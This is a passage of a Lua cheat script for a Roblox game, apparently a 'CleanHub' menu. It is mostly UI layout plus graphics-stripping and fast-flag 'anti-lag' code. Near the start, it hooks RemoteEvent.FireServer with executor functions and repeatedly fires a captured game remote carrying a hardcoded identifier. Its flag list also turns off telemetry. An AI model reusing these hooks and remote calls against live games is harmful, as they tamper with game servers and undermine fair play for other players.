local contentArea=Instance.new("Frame",mainOuter)
contentArea.Size=UDim2.new(1,-LEFT_PANEL_W,1,-CONTENT_Y)
contentArea.Position=UDim2.new(0,LEFT_PANEL_W,0,CONTENT_Y)
contentArea.BackgroundTransparency=1
contentArea.BorderSizePixel=0
contentArea.ZIndex=3
local COLUMN_W=(WIN_W-LEFT_PANEL_W-30)/2
local function makeColumnScroller(xOffset)
	local scroller=Instance.new("ScrollingFrame",contentArea)
	scroller.Size=UDim2.new(0,COLUMN_W,1,0)
	scroller.Position=UDim2.new(0.5,xOffset,0,0)
	scroller.BackgroundTransparency=1
	scroller.BorderSizePixel=0
	scroller.ScrollBarThickness=0
	scroller.ScrollingDirection=Enum.ScrollingDirection.Y
	scroller.AutomaticCanvasSize=Enum.AutomaticSize.Y
	scroller.CanvasSize=UDim2.new(0,0,0,0)
	local pad=Instance.new("UIPadding",scroller)
	pad.PaddingBottom=UDim.new(0,10)
	return scroller
end
local leftScroller=makeColumnScroller(-(COLUMN_W+3))
local rightScroller=makeColumnScroller(3)
do
	local gameplayRemote
	local resetRemoteIdentifier="f888ee6e-c86d-46e1-93d7-0639d6635d42"
	local function findGameplayRemote()
		if gameplayRemote then
			return gameplayRemote
		end
		for _,descendant in ipairs(game:GetDescendants())do
			if descendant:IsA("RemoteEvent")and descendant.Name:sub(1,3)=="RE/"then
				gameplayRemote=descendant
				break
			end
		end
		return gameplayRemote
	end
	pcall(function()
		if hookfunction and newcclosure then
			local original
			original=hookfunction(Instance.new("RemoteEvent").FireServer,newcclosure(function(remote,...)
				if not gameplayRemote and typeof(remote)=="Instance"and remote:IsA("RemoteEvent")then
					if remote.Name:sub(1,3)=="RE/"then
						gameplayRemote=remote
					end
				end
				return original(remote,...)
			end))
		end
	end)
	task.spawn(function()
		task.wait(2)
		findGameplayRemote()
	end)
	Remote.reset=function()
		if not findGameplayRemote()then
			return
		end
		local char=LP.Character
		local humanoid=char and char:FindFirstChildOfClass("Humanoid")
		if humanoid and humanoid.Health<=0 then
			pcall(function()
				gameplayRemote:FireServer(resetRemoteIdentifier,LP,"balloon")
			end)
			return
		end
		local finished=false
		local links={}
		if humanoid then
			table.insert(links,humanoid.Died:Connect(function()
				finished=true
			end))
			table.insert(links,humanoid:GetPropertyChangedSignal("Health"):Connect(function()
				if humanoid.Health<=0 then
					finished=true
				end
			end))
		end
		if char then
			table.insert(links,char.AncestryChanged:Connect(function(_,parent)
				if not parent then
					finished=true
				end
			end))
		end
		task.spawn(function()
			for _=1,50 do
				if finished then
					break
				end
				pcall(function()
					gameplayRemote:FireServer(resetRemoteIdentifier,LP,"balloon")
				end)
				task.wait()
			end
			for _,link in ipairs(links)do
				pcall(function()
					link:Disconnect()
				end)
			end
		end)
	end
end
do
	local Lighting=game:GetService("Lighting")
	local function hubConnect(signal,handler)
		return signal:Connect(function(...)
			pcall(handler,...)
		end)
	end
	local function hubSpawn(fn)
		return task.spawn(fn)
	end
	local VisualStrip={on=false,conns={}}
	VisualStrip.start=function()
		if VisualStrip.on then
			return
		end
		VisualStrip.on=true
		for _,conn in ipairs(VisualStrip.conns)do
			pcall(function()
				conn:Disconnect()
			end)
		end
		VisualStrip.conns={}
		local function isBrainrotVisual(obj)
			local heldTool=obj:FindFirstAncestorOfClass("Tool")
			if heldTool and LP.Character and obj:IsDescendantOf(LP.Character)
				and LP:GetAttribute("Stealing")==true then
				return true
			end
			for _,player in ipairs(Players:GetPlayers())do
				if player.Character and obj:IsDescendantOf(player.Character)then
					return false
				end
			end
			local current=obj
			local inAnimalPodiums,animatedModel=false,false
			for _=1,10 do
				if not current then
					break
				end
				local name=string.lower(current.Name or"")
				if string.find(name,"brainrot",1,true)then
					return true
				end
				if name=="animalpodiums"then
					inAnimalPodiums=true
				end
				if current:IsA("Model")and(current:FindFirstChildOfClass("AnimationController")
					or current:FindFirstChildOfClass("Animator"))then
					animatedModel=true
				end
				current=current.Parent
			end
			return inAnimalPodiums and animatedModel
		end
		local function strip(obj)
			if not VisualStrip.on then
				return
			end
			pcall(function()
				local brainrotVisual=isBrainrotVisual(obj)
				if obj:IsA("BasePart")then
					if obj:GetAttribute("_CleanHubShiny")~=true then
						if not brainrotVisual then
							obj.Material=Enum.Material.SmoothPlastic
							obj.MaterialVariant=""
						end
						obj.Reflectance=0
					end
					obj.CastShadow=false
					local partName=string.lower(obj.Name or"")
					if obj:FindFirstChildWhichIsA("Light",true)or string.find(partName,"light",1,true)
						or string.find(partName,"lamp",1,true)then
						obj.LocalTransparencyModifier=1
					end
					if obj:FindFirstAncestorOfClass("Accessory")then
						obj.LocalTransparencyModifier=1
					end
				elseif obj:IsA("Shirt")or obj:IsA("Pants")or obj:IsA("ShirtGraphic")or obj:IsA("CharacterMesh")then
					obj:Destroy()
				elseif obj:IsA("FaceControls")then
					obj:Destroy()
				elseif obj:IsA("Decal")or obj:IsA("Texture")or obj:IsA("SurfaceAppearance")then
					if not brainrotVisual then
						obj:Destroy()
					end
				elseif obj:IsA("SpecialMesh")then
					if not brainrotVisual then
						obj.TextureId=""
					end
				elseif obj:IsA("Animator")then
					local model=obj:FindFirstAncestorOfClass("Model")
					if not(model and Players:GetPlayerFromCharacter(model))then
						for _,track in ipairs(obj:GetPlayingAnimationTracks())do
							pcall(function()
								track:Stop(0)
								track:AdjustSpeed(0)
							end)
						end
						table.insert(VisualStrip.conns,hubConnect(obj.AnimationPlayed,function(track)
							if VisualStrip.on then
								pcall(function()
									track:Stop(0)
									track:AdjustSpeed(0)
								end)
							end
						end))
					end
				elseif obj:IsA("ParticleEmitter")or obj:IsA("Trail")or obj:IsA("Beam")or obj:IsA("Smoke")
					or obj:IsA("Fire")or obj:IsA("Sparkles")or obj:IsA("Highlight")then
					if obj.Name~="CleanHubESP_HL"then
						obj:Destroy()
					end
				elseif obj:IsA("Light")then
					local sourcePart=obj:FindFirstAncestorWhichIsA("BasePart")
					if sourcePart then
						sourcePart.LocalTransparencyModifier=1
					end
					obj:Destroy()
				elseif obj:IsA("ImageLabel")or obj:IsA("ImageButton")then
					obj.Image=""
				elseif obj:IsA("Sky")or obj:IsA("Atmosphere")or obj:IsA("Clouds")then
					if not obj:GetAttribute("_CleanHubSky")then
						obj:Destroy()
					end
				elseif obj:IsA("PostEffect")then
					if string.sub(obj.Name,1,13)~="CleanHubShiny"and not(Sky.current~="OFF"and obj:IsA("SunRaysEffect"))then
						obj:Destroy()
					end
				end
			end)
		end
		pcall(function()
			if Sky.current=="OFF"then
				Lighting.GlobalShadows=false
				Lighting.EnvironmentDiffuseScale=0
				Lighting.EnvironmentSpecularScale=0
				Lighting.FogStart=1e9
				Lighting.FogEnd=1e9
			end
			local terrain=workspace:FindFirstChildOfClass("Terrain")
			if terrain then
				terrain.Decoration=false
				terrain.WaterWaveSize=0
				terrain.WaterWaveSpeed=0
				terrain.WaterReflectance=0
				terrain.WaterTransparency=1
			end
			for _,effect in ipairs(Lighting:GetDescendants())do
				strip(effect)
			end
		end)
		hubSpawn(function()
			for index,obj in ipairs(workspace:GetDescendants())do
				if not VisualStrip.on then
					return
				end
				strip(obj)
				if index%200==0 then
					task.wait()
				end
			end
		end)
		table.insert(VisualStrip.conns,hubConnect(workspace.DescendantAdded,function(obj)
			task.defer(strip,obj)
		end))
		table.insert(VisualStrip.conns,hubConnect(Lighting.DescendantAdded,function(obj)
			task.defer(strip,obj)
		end))
	end
	VisualStrip.stop=function()
		VisualStrip.on=false
		for _,conn in ipairs(VisualStrip.conns or{})do
			pcall(function()
				conn:Disconnect()
			end)
		end
		VisualStrip.conns={}
	end
	local function enablePotatoGraphics()
		State.potatoGraphicsEnabled=true
		pcall(VisualStrip.start)
	end
	local function disablePotatoGraphics()
		State.potatoGraphicsEnabled=false
		pcall(VisualStrip.stop)
	end
	local _alSaved=setmetatable({},{__mode="k"})
	local _alAnimators=setmetatable({},{__mode="k"})
	local _alStoppedTracks=setmetatable({},{__mode="k"})
	local _alGeneration=0
	local _alConns={}
	local _alLightOrig=nil
	local _alRunning=false
	local AL_LOW_FLAGS={
		{"DFIntClusterSenderMaxJoinBandwidthBps","2100000000"},
		{"DFIntClusterSenderMaxUpdateBandwidthBps","2100000000"},
		{"DFIntServerFramesBetweenJoins","1"},
		{"DFIntRaknetBandwidthInfluxHundredthsPercentageV2","10000"},
		{"DFIntConnectionMTUSize","1400"},
		{"FIntRakNetResendBufferArrayLength","1024"},
		{"DFIntRakNetNakResendDelayMsMax","1"},
		{"DFIntWaitOnUpdateNetworkLoopEndedMS","100"},
		{"DFIntWaitOnRecvFromLoopEndedMS","100"},
		{"DFIntLargePacketQueueSizeCutoffMB","1000"},
		{"DFIntSendRakNetStatsInterval","2147483647"},
		{"DFIntRakNetLoopMs","1"},
		{"DFIntRakNetSelectTimeoutMs","1"},
		{"DFIntNetworkClusterPacketCacheNumParallelTasks","8"},
		{"DFIntReplicationDataCacheNumParallelTasks","8"},
		{"DFIntMegaReplicatorNumParallelTasks","16"},
		{"DFIntMaxProcessPacketsStepsPerCyclic","512"},
		{"DFIntMaxProcessPacketsStepsAccumulated","0"},
		{"DFIntMaxProcessPacketsJobScaling","1000"},
		{"DFIntClientPacketMaxFrameMicroseconds","200000"},
		{"DFIntClientPacketExcessMicroseconds","10000"},
		{"DFIntClientPacketMinMicroseconds","1"},
		{"DFIntClientPacketMaxDelayMs","1"},
		{"DFIntMaxWaitTimeBeforeForcePacketProcessMS","1"},
		{"DFIntMaxFrameBufferSize","4"},
		{"DFIntBufferCompressionThreshold","100"},
		{"DFIntOverrideISRReplicatorStepBandwidthBytes","131072"},
		{"DFIntTaskSchedulerJobInitThreads","8"},
		{"DFIntTaskSchedulerJobInGameThreads","8"},
		{"FIntTaskSchedulerAutoThreadLimit","16"},
		{"FIntTaskSchedulerAsyncTasksMinimumThreadCount","4"},
		{"DFIntRuntimeConcurrency","16"},
		{"FIntSimWorldTaskQueueParallelTasks","20"},
		{"DFIntHttpBatchLimit","256"},
		{"FIntHttpBatchLimit","256"},
		{"DFIntHttpCurlConnectionCacheSize","512"},
		{"FIntDefaultMeshCacheSizeMB","512"},
		{"DFIntMemCacheMaxCapacityMB","256"},
		{"DFIntNumAssetsMaxToPreload","1"},
		{"DFFlagEnableSoundPreloading","false"},
		{"FFlagSlimContentProvider","true"},
		{"DFFlagDebugSkipMeshVoxelizer","true"},
		{"DFFlagTextureQualityOverrideEnabled","true"},
		{"DFIntTextureQualityOverride","0"},
		{"FIntDebugTextureManagerSkipMips","7"},
		{"DFIntDebugLimitMinTextureResolutionWhenSkipMips","8"},
		{"FFlagTM2SkipMipsForUnstreamable2","true"},
		{"DFFlagDoNotSkipMipsBasedOnSystemMemoryPS","true"},
		{"FFlagRenderUseTextureManager224","false"},
		{"DFIntDebugFRMQualityLevelOverride","1"},
		{"DFFlagDebugPauseVoxelizer","true"},
		{"FFlagFastGPULightCulling3","true"},
		{"FIntRenderLocalLightFadeInMs","0"},
		{"FIntRenderLocalLightUpdatesMax","1"},
		{"FIntRenderShadowmapBias","0"},
		{"FIntSSAOMipLevels","0"},
		{"FIntDebugForceMSAASamples","1"},
		{"FIntDebugFRMOptionalMSAALevelOverride","0"},
		{"FIntRobloxGuiBlurIntensity","0"},
		{"FIntFRMMinGrassDistance","0"},
		{"FIntFRMMaxGrassDistance","0"},
		{"DFFlagCoreScriptTelemetry2","false"},
		{"DFFlagBrowserTrackerIdTelemetryEnabled","false"},
		{"FFlagPerfDataOnTelemetryV2","false"},
		{"FFlagSendRenderFidelityTelemetry2","false"},
		{"FFlagEnableTelemetryServiceMemoryCPUInfo","false"},
		{"DFIntTelemetryProfilerHundredthsPercentage","0"},
		{"FIntTelemetryProfilerFrequency","0"},
		{"FIntPerformanceTelemetryQueueProcessLimit","0"},
		{"DFIntContentProviderPreloadHangTelemetryHundredthsPercentage","0"},
	}
	local function _alApplyLowFlags()
		local setter=setfflag or set_fflag
		local getter=getfflag or get_fflag
		if type(setter)~="function"then
			return
		end
		for _,flag in ipairs(AL_LOW_FLAGS)do
			local canSet=true
			if type(getter)=="function"then
				local ok,current=pcall(getter,flag[1])
				canSet=ok and current~=nil
			end
			if canSet then
				pcall(setter,flag[1],tostring(flag[2]))
			end
		end
	end
	local function _alSaveLighting()
		if _alLightOrig then
			return
		end
		_alLightOrig={
			Brightness=Lighting.Brightness,
			ClockTime=Lighting.ClockTime,
			OutdoorAmbient=Lighting.OutdoorAmbient,
			Ambient=Lighting.Ambient,
			GlobalShadows=Lighting.GlobalShadows,
			EnvironmentDiffuseScale=Lighting.EnvironmentDiffuseScale,
			EnvironmentSpecularScale=Lighting.EnvironmentSpecularScale,
			FogStart=Lighting.FogStart,
			FogEnd=Lighting.FogEnd,
		}
	end
	local function _alApplyLowPermanentSettings()
		pcall(function()
			settings().Rendering.QualityLevel=Enum.QualityLevel.Level01
		end)
		pcall(function()
			UserSettings():GetService("UserGameSettings").SavedQualityLevel=Enum.SavedQualitySetting.QualityLevel1
		end)
		pcall(function()
			if Sky.current=="OFF"then
				Lighting.GlobalShadows=false
				Lighting.EnvironmentDiffuseScale=0
				Lighting.EnvironmentSpecularScale=0
				Lighting.FogStart=0
				Lighting.FogEnd=1e10
			end
		end)
		pcall(function()
			local atmosphere=Sky.current=="OFF"and Lighting:FindFirstChildOfClass("Atmosphere")
			if atmosphere then
				atmosphere.Density=0
				atmosphere.Glare=0
				atmosphere.Haze=0
			end
		end)
		pcall(function()
			local terrain=workspace:FindFirstChildOfClass("Terrain")
			if terrain then
				terrain.Decoration=false
				terrain.WaterWaveSize=0
				terrain.WaterWaveSpeed=0
				terrain.WaterReflectance=0
				local clouds=Sky.current=="OFF"and terrain:FindFirstChildOfClass("Clouds")
				if clouds then
					clouds.Enabled=false
				end
			end
		end)
	end
	local function _alChange(object,property,value)
		pcall(function()
			local original=object[property]
			if original==value then
				return
			end
			object[property]=value
			local bucket=_alSaved[object]
			if not bucket then
				bucket={}
				_alSaved[object]=bucket
			end
			if not bucket[property]then
				bucket[property]={value=original}
			end
		end)
	end
	local function _alIsProtectedVisual(object)
		if object:GetAttribute("_CleanHubShiny")==true then
			return true
		end
		if Sky.current~="OFF"and(object:IsA("Sky")or object:IsA("Atmosphere")or object:IsA("Clouds")or object:IsA("SunRaysEffect"))then
			return true
		end
		local tagged=object
		while tagged and tagged~=Lighting do
			if tagged:GetAttribute("_CleanHubSky")==true then
				return true
			end
			tagged=tagged.Parent
		end
		local char=LP.Character
		if char and(object==char or object:IsDescendantOf(char))then
			return true
		end
		local parent=object
		while parent and parent~=workspace do
			if parent:IsA("LayerCollector")or parent:IsA("GuiObject")or parent:IsA("GuiBase2d")then
				return true
			end
			local name=parent.Name or""
			if name:match("^CleanHub")then
				return true
			end
			parent=parent.Parent
		end
		return false
	end
	local function applyAntiLagDerender(obj)
		pcall(function()
			if not _alRunning then
				return
			end
			if _alIsProtectedVisual(obj)then
				return
			end
			if obj:IsA("Terrain")then
				_alChange(obj,"Decoration",false)
				_alChange(obj,"WaterWaveSize",0)
				_alChange(obj,"WaterWaveSpeed",0)
				_alChange(obj,"WaterReflectance",0)
				_alChange(obj,"WaterTransparency",1)
			end
			if obj:IsA("BasePart")then
				_alChange(obj,"Material",Enum.Material.Plastic)
				_alChange(obj,"MaterialVariant","")
				_alChange(obj,"Reflectance",0)
				_alChange(obj,"CastShadow",false)
				if obj:IsA("MeshPart")then
					_alChange(obj,"TextureID","")
					_alChange(obj,"RenderFidelity",Enum.RenderFidelity.Performance)
					_alChange(obj,"DoubleSided",false)
				elseif obj:IsA("PartOperation")then
					_alChange(obj,"RenderFidelity",Enum.RenderFidelity.Performance)
				end
			elseif obj:IsA("SpecialMesh")then
				_alChange(obj,"TextureId","")
			elseif obj:IsA("SurfaceAppearance")then
				_alChange(obj,"Parent",nil)
			elseif obj:IsA("Decal")or obj:IsA("Texture")then
				_alChange(obj,"Transparency",1)
				_alChange(obj,"Texture","")
			elseif obj:IsA("ParticleEmitter")then
				_alChange(obj,"Enabled",false)
				_alChange(obj,"Rate",0)
				pcall(function()
					obj:Clear()
				end)
			elseif obj:IsA("Trail")then
				_alChange(obj,"Enabled",false)
				pcall(function()
					obj:Clear()
				end)
			elseif obj:IsA("Beam")or obj:IsA("Fire")or obj:IsA("Smoke")
				or obj:IsA("Sparkles")or obj:IsA("Light")or obj:IsA("PostEffect")
				or obj:IsA("Clouds")then
				_alChange(obj,"Enabled",false)
			elseif obj:IsA("Atmosphere")then
				_alChange(obj,"Density",0)
				_alChange(obj,"Haze",0)
				_alChange(obj,"Glare",0)
			elseif obj:IsA("Sky")then
				for _,face in ipairs({
					"SkyboxBk","SkyboxDn","SkyboxFt","SkyboxLf","SkyboxRt","SkyboxUp","SunTextureId",
					"MoonTextureId",
				})do
					_alChange(obj,face,"")
				end
				_alChange(obj,"StarCount",0)
				_alChange(obj,"CelestialBodiesShown",false)
			elseif obj:IsA("Shirt")then
				_alChange(obj,"ShirtTemplate","")
			elseif obj:IsA("Pants")then
				_alChange(obj,"PantsTemplate","")
			elseif obj:IsA("ShirtGraphic")then
				_alChange(obj,"Graphic","")
			elseif obj:IsA("Animator")then
				if not _alAnimators[obj]then
					local char=LP.Character
					if not(char and obj:IsDescendantOf(char))then
						_alAnimators[obj]=true
						local token=_alGeneration
						local ok,conn=pcall(function()
							return hubConnect(obj.AnimationPlayed,function(track)
								if not _alRunning or _alGeneration~=token then
									return
								end
								task.defer(function()
									if _alRunning and _alGeneration==token then
										pcall(function()
											track:Stop(0)
										end)
									end
								end)
							end)
						end)
						if ok then
							table.insert(_alConns,conn)
						end
						pcall(function()
							for _,track in ipairs(obj:GetPlayingAnimationTracks())do
								if track.IsPlaying then
									_alStoppedTracks[track]={
										animator=obj,
										time=track.TimePosition,
										speed=track.Speed,
									}
									track:Stop(0)
								end
							end
						end)
					end
				end
			end
		end)
	end
	local function enableAntiLag()
		if _alRunning then
			return
		end
		_alRunning=true
		State.antiLagEnabled=true
		_alGeneration=_alGeneration+1
		local token=_alGeneration
		_alSaveLighting()
		_alApplyLowFlags()
		_alApplyLowPermanentSettings()
		for _,delaySeconds in ipairs({2,6,12,20})do
			task.delay(delaySeconds,function()
				if _alRunning and _alGeneration==token then
					_alApplyLowFlags()
				end
			end)
		end
		pcall(function()
			game:GetService("ReplicatedFirst"):RemoveDefaultLoadingScreen()
		end)
		table.insert(_alConns,hubConnect(workspace.DescendantAdded,function(obj)
			task.defer(function()
				if _alRunning and _alGeneration==token then
					pcall(applyAntiLagDerender,obj)
				end
			end)
		end))
		table.insert(_alConns,hubConnect(Lighting.DescendantAdded,function(obj)
			task.defer(function()
				if _alRunning and _alGeneration==token then
					pcall(applyAntiLagDerender,obj)
				end
			end)
		end))
		local function walkBatched(roots,apply,shouldContinue)
			hubSpawn(function()
				local pending={}
				for _,root in ipairs(roots)do
					if root then
						local ok,children=pcall(function()
							return root:GetChildren()
						end)
						if ok then
							for _,c in ipairs(children)do
								table.insert(pending,c)
							end
						end
					end
				end
				while#pending>0 and _alRunning and _alGeneration==token and shouldContinue()do
					local deadline=os.clock()+0.0008
					while#pending>0 and os.clock()<deadline do
						local obj=table.remove(pending)
						pcall(apply,obj)
						local ok,children=pcall(function()
							return obj:GetChildren()
						end)
						if ok then
							for _,c in ipairs(children)do
								table.insert(pending,c)
							end
						end
					end
					RunService.Heartbeat:Wait()
				end
			end)
		end
		walkBatched({workspace,Lighting},applyAntiLagDerender,function()
			return _alRunning and _alGeneration==token
		end)
	end
	local function disableAntiLag()
		if not _alRunning then
			State.antiLagEnabled=false
			return
		end
		_alRunning=false
		State.antiLagEnabled=false
		_alGeneration=_alGeneration+1
		for _,conn in ipairs(_alConns)do
			pcall(function()
				conn:Disconnect()
			end)
		end
		_alConns={}
		for object,properties in pairs(_alSaved)do
			for property,original in pairs(properties)do
				pcall(function()
					object[property]=original.value
				end)
			end
		end
		_alSaved=setmetatable({},{__mode="k"})
		_alAnimators=setmetatable({},{__mode="k"})
		for track,state in pairs(_alStoppedTracks)do
			pcall(function()
				if state.animator.Parent and not track.IsPlaying then
					track:Play(0,1,state.speed)
					track.TimePosition=state.time
				end
			end)
		end
		_alStoppedTracks=setmetatable({},{__mode="k"})
		if _alLightOrig then
			pcall(function()
				Lighting.Brightness=_alLightOrig.Brightness
				Lighting.ClockTime=_alLightOrig.ClockTime
				Lighting.OutdoorAmbient=_alLightOrig.OutdoorAmbient
				Lighting.Ambient=_alLightOrig.Ambient
				Lighting.GlobalShadows=_alLightOrig.GlobalShadows
				Lighting.EnvironmentDiffuseScale=_alLightOrig.EnvironmentDiffuseScale
				Lighting.EnvironmentSpecularScale=_alLightOrig.EnvironmentSpecularScale
				Lighting.FogStart=_alLightOrig.FogStart
				Lighting.FogEnd=_alLightOrig.FogEnd
			end)
			_alLightOrig=nil
		end
		if State.potatoGraphicsEnabled then
			task.defer(enablePotatoGraphics)
		end
		if Sky.current~="OFF"then
			pcall(Sky.apply,Sky.current)
		end
	end
	Perf.enableAntiLag=enableAntiLag
	Perf.disableAntiLag=disableAntiLag
	Perf.enablePotato=enablePotatoGraphics
	Perf.disablePotato=disablePotatoGraphics
	Perf.applyHideButtons=function(state)
		State.hideButtons=state==true
		if mobilePanel then
			mobilePanel.Visible=not State.hideButtons
		end
	end
end
local leftCol=Instance.new("Frame",leftScroller)
leftCol.Size=UDim2.new(1,0,0,0)
leftCol.BackgroundTransparency=1
leftCol.AutomaticSize=Enum.AutomaticSize.Y
local leftLayout=Instance.new("UIListLayout",leftCol)
leftLayout.SortOrder=Enum.SortOrder.LayoutOrder
leftLayout.Padding=UDim.new(0,0)
local rightCol=Instance.new("Frame",rightScroller)
rightCol.Size=UDim2.new(1,0,0,0)
rightCol.BackgroundTransparency=1
rightCol.AutomaticSize=Enum.AutomaticSize.Y
local rightLayout=Instance.new("UIListLayout",rightCol)
rightLayout.SortOrder=Enum.SortOrder.LayoutOrder
rightLayout.Padding=UDim.new(0,0)
local function addToColumn(col,element)
	element.Parent=col
	element.LayoutOrder=#col:GetChildren()+1
end
local function mkRowCard(row)
	local card=Instance.new("Frame",row)
	card.Name="Card"
	card.Size=UDim2.new(1,-6,1,-4)
	card.Position=UDim2.new(0,3,0,2)
	card.BackgroundColor3=C.rowBg
	card.BackgroundTransparency=0.7
	card.BorderSizePixel=0
	card.ZIndex=1
	mkCorner(card,10)
	local cardStroke=mkStroke(card,C.rowBorder,1)
	cardStroke.Transparency=0.5
	return card
end
local function makeGapInCol(col,px)
	local f=Instance.new("Frame")
	f.Size=UDim2.new(1,0,0,px or 4)
	f.BackgroundTransparency=1
	f.BorderSizePixel=0
	addToColumn(col,f)
end
local function makeSectionHeaderInCol(col,label)
	local wrap=Instance.new("Frame")
	wrap.Size=UDim2.new(1,0,0,20)
	wrap.BackgroundTransparency=1
	wrap.BorderSizePixel=0
	local text=label and label:upper()or""
	local bar=Instance.new("Frame",wrap)
	bar.Size=UDim2.new(0,3,0,11)
	bar.Position=UDim2.new(0,6,0.5,-5)
	bar.BackgroundColor3=C.red
	bar.BorderSizePixel=0
	mkCorner(bar,2)
	local tw=game:GetService("TextService"):GetTextSize(text,10,Enum.Font.GothamBlack,Vector2.new(400,20)).X
	local rule=Instance.new("Frame",wrap)
	rule.Size=UDim2.new(1,-(tw+26),0,1)
	rule.Position=UDim2.new(0,tw+20,0.5,0)
	rule.BackgroundColor3=C.red
	rule.BorderSizePixel=0
	local ruleGrad=Instance.new("UIGradient",rule)
	ruleGrad.Transparency=NumberSequence.new(0.35,1)
	local lbl=Instance.new("TextLabel",wrap)
	lbl.Size=UDim2.new(1,-20,1,0)
	lbl.Position=UDim2.new(0,14,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=text
	lbl.TextColor3=C.sectionTxt
	lbl.Font=Enum.Font.GothamBlack
	lbl.TextSize=10
	lbl.TextStrokeTransparency=0.3
	lbl.TextStrokeColor3=Color3.fromRGB(0,0,0)
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	addToColumn(col,wrap)
end
local function makeInputRowInCol(col,label,default,onChange)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,34)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local lbl=Instance.new("TextLabel",row)
	lbl.Size=UDim2.new(1,-72,1,0)
	lbl.Position=UDim2.new(0,8,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=label
	pcall(function()
		lbl.AutoLocalize=false
	end)
	lbl.TextColor3=C.rowLabel
	lbl.Font=Enum.Font.GothamBold
	lbl.TextSize=10
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	local box=Instance.new("TextBox",row)
	box.Size=UDim2.new(0,50,0,24)
	box.Position=UDim2.new(1,-62,0.5,-12)
	box.BackgroundColor3=C.inputBg
	box.BackgroundTransparency=0.7
	box.BorderSizePixel=0
	box.Text=tostring(default)
	box.TextColor3=C.inputTxt
	box.Font=Enum.Font.GothamBold
	box.TextSize=11
	box.ClearTextOnFocus=false
	box.ZIndex=8
	mkCorner(box,6)
	local bs=Instance.new("UIStroke",box)
	bs.Color=C.inputBorder
	bs.Thickness=1
	bs.Transparency=0.25
	box.Focused:Connect(function()
		TweenService:Create(bs,TweenInfo.new(0.12),{Color=C.inputFocus,Transparency=0.45}):Play()
	end)
	box.FocusLost:Connect(function()
		TweenService:Create(bs,TweenInfo.new(0.12),{Color=C.inputBorder,Transparency=0.25}):Play()
		if onChange then
			local n=tonumber(box.Text)
			if n then
				onChange(n)
			else
				box.Text=tostring(default)
			end
			Config.request()
		end
	end)
	addToColumn(col,row)
	return box,row
end
local function getKeyDisplayName(kc)
	if typeof(kc)~="EnumItem"or kc==Enum.KeyCode.Unknown then
		return"None"
	end
	return kc.Name
end
local function makeKeyBox(parent,keyName,rightOffset)
	local kbtn=Instance.new("TextButton",parent)
	kbtn.Size=UDim2.new(0,48,0,20)
	kbtn.AnchorPoint=Vector2.new(1,0.5)
	kbtn.Position=UDim2.new(1,-rightOffset,0.5,0)
	kbtn.BackgroundColor3=C.chipBg
	kbtn.BackgroundTransparency=0.15
	kbtn.BorderSizePixel=0
	kbtn.Text=getKeyDisplayName(Keys[keyName])
	kbtn.TextColor3=C.chipTxt
	kbtn.Font=Enum.Font.GothamBold
	kbtn.TextSize=10
	kbtn.TextScaled=true
	kbtn.AutoButtonColor=false
	kbtn.ZIndex=9
	local sz=Instance.new("UITextSizeConstraint",kbtn)
	sz.MaxTextSize=10
	sz.MinTextSize=6
	local pad=Instance.new("UIPadding",kbtn)
	pad.PaddingLeft=UDim.new(0,3)
	pad.PaddingRight=UDim.new(0,3)
	mkCorner(kbtn,6)
	local ks=mkStroke(kbtn,C.chipBorder,1)
	local listening=false
	local lconn
	local prevText=kbtn.Text
	local listenStart=0
	local function stopL(key,assign)
		listening=false
		if lconn then
			lconn:Disconnect()
			lconn=nil
		end
		TweenService:Create(ks,TweenInfo.new(0.12),{Color=C.chipBorder}):Play()
		if assign then
			if key~=Enum.KeyCode.Unknown then
				for name,v in pairs(Keys)do
					if name~=keyName and v==key then
						Keys[name]=Enum.KeyCode.Unknown
						if UI.keybinds[name]then
							UI.keybinds[name].Text="None"
						end
					end
				end
			end
			Keys[keyName]=key
			kbtn.Text=getKeyDisplayName(key)
			Config.request()
		else
			kbtn.Text=prevText
		end
	end
	kbtn.MouseButton1Click:Connect(function()
		if listening then
			stopL(nil,false)
			return
		end
		prevText=kbtn.Text
		listening=true
		listenStart=tick()
		kbtn.Text="..."
		TweenService:Create(ks,TweenInfo.new(0.12),{Color=C.inputFocus}):Play()
		lconn=UIS.InputBegan:Connect(function(inp)
			if not listening then
				return
			end
			local t=inp.UserInputType
			local isGp=t==Enum.UserInputType.Gamepad1
				or t==Enum.UserInputType.Gamepad2
				or t==Enum.UserInputType.Gamepad3
				or t==Enum.UserInputType.Gamepad4
			if t~=Enum.UserInputType.Keyboard and not isGp then
				return
			end
			local kc=inp.KeyCode
			if kc==Enum.KeyCode.Unknown then
				return
			end
			if kc==Enum.KeyCode.Escape then
				stopL(nil,false)
				return
			end
			if isGp and tick()-listenStart<0.15 then
				return
			end
			if kc==Enum.KeyCode.Backspace or kc==Enum.KeyCode.Delete then
				stopL(Enum.KeyCode.Unknown,true)
				return
			end
			stopL(kc,true)
		end)
	end)
	UI.keybinds[keyName]=kbtn
	return kbtn
end
local function makeKeyOnlyRow(col,label,keyName)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,34)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local lbl=Instance.new("TextLabel",row)
	lbl.Size=UDim2.new(1,-70,1,0)
	lbl.Position=UDim2.new(0,6,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=label
	lbl.TextColor3=C.rowLabel
	lbl.Font=Enum.Font.GothamBold
	lbl.TextSize=10
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	makeKeyBox(row,keyName,8)
	addToColumn(col,row)
end
local function makeModeRowInCol(col,title,keyName,onClick)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,38)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	local card=mkRowCard(row)
	local titleLbl=Instance.new("TextLabel",row)
	titleLbl.Size=UDim2.new(1,-66,1,0)
	titleLbl.Position=UDim2.new(0,8,0,0)
	titleLbl.BackgroundTransparency=1
	titleLbl.Text=title
	titleLbl.TextColor3=C.rowLabel
	titleLbl.Font=Enum.Font.GothamBold
	titleLbl.TextSize=10
	titleLbl.TextXAlignment=Enum.TextXAlignment.Left
	titleLbl.TextTruncate=Enum.TextTruncate.AtEnd
